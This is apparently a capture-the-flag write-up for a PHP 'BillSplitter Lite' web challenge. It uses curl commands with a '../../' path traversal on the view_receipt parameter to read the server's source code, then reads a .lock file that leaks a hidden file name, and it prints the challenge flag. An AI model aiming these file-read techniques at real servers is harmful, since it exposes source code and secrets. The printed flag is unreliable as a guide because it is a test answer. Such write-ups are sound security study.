## Description
>My friends and I built the BillSplitter Lite app to track our expenses and settle debts. It uses some extremely advanced math to make sure everyone pays exactly what they owe... Can you find the hidden administrative fee?

>52.59.124.14:5070 

## Reconnaissance

The application is a **PHP 8.0 BillSplitter** running on **Apache/Debian**.

Functionality observed:

- **POST** names and amounts to create transaction records (stored as files on disk)
- **GET** `?view_receipt=<name>` to read stored receipt files

A system note hints at a hidden behavior:

> *We add a secret administrative fee of 0.01 to every calculation.*
> 

Additionally, the **Vault Balance** always starts at `0.01000`, even with no user transactions - indicating the presence of a hidden file contributing `0.01`.

## Source Code Recovery (via Part 1)

Part 1 (port `5069`) contains an unpatched path traversal vulnerability in `view_receipt`, which can be abused to read the source code of Part 2.

### Exploit to Read Source

```bash
curl -s -c /tmp/p1 -X POST"http://52.59.124.14:5069/" \
  -d'names[]=a&amounts[]=1' > /dev/null

curl -s -b /tmp/p1 \"http://52.59.124.14:5069/?view_receipt=../../../../../var/www/html/index.php"
```

## Relevant Source Code (index.php)

### Secret File Creation

```php
// Per-session user directory
$upload_dir = '/var/www/html/users/';
$user_dir = $upload_dir . $_SESSION['user_id'] . '/';

// Secret file creation (once per session)
$secret_name = "secret_" . $random_suffix; // 8 random alphanumeric chars
$content = "0.01\n" . trim(file_get_contents('/flag.txt'));

file_put_contents($user_dir . $secret_name, $content);
file_put_contents($user_dir . '.lock', $secret_name); // .lock stores filename

```

### Name Sanitization

```php
$clean_name =preg_replace('/[^a-zA-Z0-9_]/','',$name_input);
```

- Removes dots, slashes, and special characters
- Prevents `../` traversal via POST input

### File Viewer

```php
$target =$user_dir .$_GET['view_receipt'];if (file_exists($target)) {$lfi_content =file_get_contents($target);
}
```

- `view_receipt` is appended directly
- No sanitization is applied
- Path traversal attempts fail in Part 2, likely due to Apache or `.htaccess` rules

## Key Observation

- Files starting with `secret_` are hidden from the UI
- The `.lock` file:
    - Stores the secret filename
    - Is excluded only from **total calculation**
    - Is **still readable** via `view_receipt`

This creates an **information disclosure primitive**.

## Exploitation

### Step 1 - Initialize Session

```bash
curl -s -c /tmp/c -X POST"http://52.59.124.14:5070/" \
  -d'names[]=a&amounts[]=1' > /dev/null
```

- Creates session directory
- Generates hidden `secret_*` file
- Writes secret filename into `.lock`

---

### Step 2 - Read `.lock`

```bash
curl -s -b /tmp/c \"http://52.59.124.14:5070/?view_receipt=.lock"
```

The `.lock` file is fully accessible.

---

### Step 3 - Read Secret File

```bash
curl -s -b /tmp/c \"http://52.59.124.14:5070/?view_receipt=secret_uJ6QGjoE"
```

![alt text](image-1.png)

`ENO{s33ms_l1k3_w3_h4d_4_pr0bl3m_k33p_y0ur_fl04t1ng_p01nts_1n_ch3ck}`